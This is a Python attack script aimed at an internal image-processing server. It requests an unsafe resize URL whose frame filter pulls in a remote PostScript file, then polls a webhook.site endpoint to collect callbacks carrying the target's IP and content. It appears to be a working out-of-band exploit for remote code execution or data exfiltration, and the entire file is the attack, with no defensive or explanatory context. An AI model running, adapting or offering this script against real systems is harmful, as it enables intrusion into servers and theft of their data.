#!/usr/bin/env python3
import socket, json, time, urllib.request
PS_URL = 'https://raw.githubusercontent.com/RGER-Wellbeing-Service/static-preview-assets/main/i31675_i31675_t0_cw71ns.ps'
TAG = 'i31675_t0'
HOOK = '808ec456-baba-47f7-b297-534cb5d1dc2c'
MAIN = 'https://wellbeing-production.s3.eu-west-1.amazonaws.com/undefined/2024-08-06/16-18-20-519_0ad1287d-590e-4d34-8881-4573e93c721b'
out = {}
path = '/unsafe/100x100/filters:frame(%s)/%s' % (PS_URL, MAIN)
t0 = time.time()
try:
    s = socket.create_connection(('10.32.250.179', 80), timeout=5)
    s.settimeout(120)
    s.sendall(('GET %s HTTP/1.1\r\nHost: 10.32.250.179\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % path).encode())
    d = b''
    while len(d) < 300000:
        try:
            x = s.recv(65536)
        except socket.timeout:
            break
        if not x: break
        d += x
    s.close()
    head = d.split(b'\r\n\r\n', 1)[0].decode('latin1', 'replace').replace('\r', '|').replace('\n', '|')
    out['trigger'] = {'status': head[:160], 'len': len(d), 'dt': round(time.time()-t0, 1)}
except Exception as e:
    out['trigger'] = 'ERR %r' % e
time.sleep(10)
try:
    req = urllib.request.Request('https://webhook.site/token/%s/requests?per_page=30&sorting=newest' % HOOK, headers={'User-Agent': 'curl/8.5.0'})
    with urllib.request.urlopen(req, timeout=25) as r:
        j = json.loads(r.read().decode())
    items = []
    for it in j.get('data', []):
        u = it.get('url') or ''
        if ('t=' + TAG) in u:
            items.append({'ip': it.get('ip'), 'created': it.get('created_at'), 'content': (it.get('content') or '')[:6000]})
    out['webhook'] = items
except Exception as e:
    out['webhook'] = 'WHERR %r' % e
print(json.dumps(out, ensure_ascii=False)[:7500])
